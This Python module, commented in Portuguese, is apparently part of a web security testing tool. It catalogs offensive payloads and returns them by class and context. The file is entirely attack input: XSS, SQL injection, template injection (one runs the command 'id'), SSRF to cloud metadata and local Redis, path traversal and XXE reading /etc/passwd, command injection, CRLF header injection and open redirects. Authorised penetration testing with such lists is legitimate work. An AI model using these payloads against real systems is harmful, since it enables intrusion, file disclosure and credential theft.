"""Catálogo de payloads ofensivos e gerador por classe/contexto.

Todos os payloads usam domínios `.invalid` e marcadores sintéticos: nenhum
aponta para serviço externo real.
"""
from __future__ import annotations

import urllib.parse

# klass -> contexto -> lista de payloads
CATALOG: dict[str, dict[str, list[str]]] = {
    "xss": {
        "html": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "\"><svg/onload=alert(1)>",
            "</title><script>alert(1)</script>",
        ],
        "attr": [
            "\" autofocus onfocus=alert(1) x=\"",
            "' onfocus=alert(1) autofocus='",
            "\"><svg/onload=alert(1)>",
        ],
        "js": ["';alert(1);//", "\";alert(1);//", "`;alert(1);//"],
        "url": ["javascript:alert(1)", "data:text/html,<script>alert(1)</script>"],
        "dom": ["<img src=x onerror=alert(1)>", "#<img src=x onerror=alert(1)>"],
    },
    "sqli": {
        "error": ["'", "\"", "')", "';-- -", "'\"-- -"],
        "boolean": ["1' AND '1'='1", "1' AND '1'='2", "1 OR 1=1", "1' OR '1'='1'-- -", "1) AND (1=1"],
        "time": ["1' AND SLEEP(3)-- -", "1'||pg_sleep(3)-- -", "1; WAITFOR DELAY '0:0:3'--"],
        "union": ["' UNION SELECT NULL-- -", "1 UNION SELECT NULL,NULL-- -"],
        "stacked": ["1; SELECT 1-- -"],
    },
    "ssti": {
        "generic": ["{{7*7}}", "${7*7}", "<%= 7*7 %>", "#{7*7}", "[[${7*7}]]"],
        "jinja": ["{{config}}", "{{7*'7'}}"],
        "twig": ["{{7*'7'}}", "{{_self.env.registerUndefinedFilterCallback('id')}}"],
    },
    "ssrf": {
        "url": [
            "http://169.254.169.254/latest/meta-data/",
            "http://127.0.0.1/",
            "http://[::1]/",
            "file:///etc/hostname",
            "gopher://127.0.0.1:6379/_PING",
            "dict://127.0.0.1:6379/INFO",
        ],
        "filter-bypass": [
            "http://0x7f000001/",
            "http://2130706433/",
            "http://127.0.0.1.nip.io/",
            "http://localhost:80/",
        ],
    },
    "path_traversal": {
        "unix": [
            "../../../../etc/passwd",
            "....//....//....//etc/passwd",
            "..%2f..%2f..%2fetc%2fpasswd",
            "/etc/passwd",
            "../../../../etc/hostname",
        ],
        "windows": ["..\\..\\..\\..\\windows\\win.ini", "..%5c..%5cwindows%5cwin.ini"],
    },
    "open_redirect": {
        "url": [
            "https://evil.invalid/",
            "//evil.invalid/",
            "https:/evil.invalid/",
            "https:evil.invalid/",
            "/\\evil.invalid/",
        ],
    },
    "crlf": {
        "generic": ["%0d%0aX-Dany-Injected:%201", "\r\nX-Dany-Injected: 1", "%0aX-Dany-Injected:%201"],
    },
    "nosql": {
        "operator": ["[$ne]=1", "{\"$ne\":null}", "{\"$gt\":\"\"}", "' || '1'=='1"],
    },
    "command": {
        "generic": [";id", "|id", "&& id", "$(id)", "`id`", "%0aid"],
    },
    "xxe": {
        "generic": [
            "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>",
        ],
    },
}


def classes() -> list[str]:
    return sorted(CATALOG)


def contexts(klass: str) -> list[str]:
    return sorted(CATALOG.get(klass, {}))


def generate(klass: str, context: str | None = None) -> list[dict[str, str]]:
    """Devolve [{payload, context}] para a classe (e contexto, se informado)."""
    klass = klass.lower()
    if klass not in CATALOG:
        raise KeyError(f"classe de payload desconhecida: {klass}")
    bucket = CATALOG[klass]
    if context is not None:
        if context not in bucket:
            raise KeyError(f"contexto {context!r} não existe para {klass}; use: {', '.join(contexts(klass))}")
        return [{"payload": p, "context": context} for p in bucket[context]]
    out = []
    for ctx in sorted(bucket):
        for p in bucket[ctx]:
            out.append({"payload": p, "context": ctx})
    return out


def url_encode(payload: str, double: bool = False) -> str:
    once = urllib.parse.quote(payload, safe="")
    return urllib.parse.quote(once, safe="") if double else once
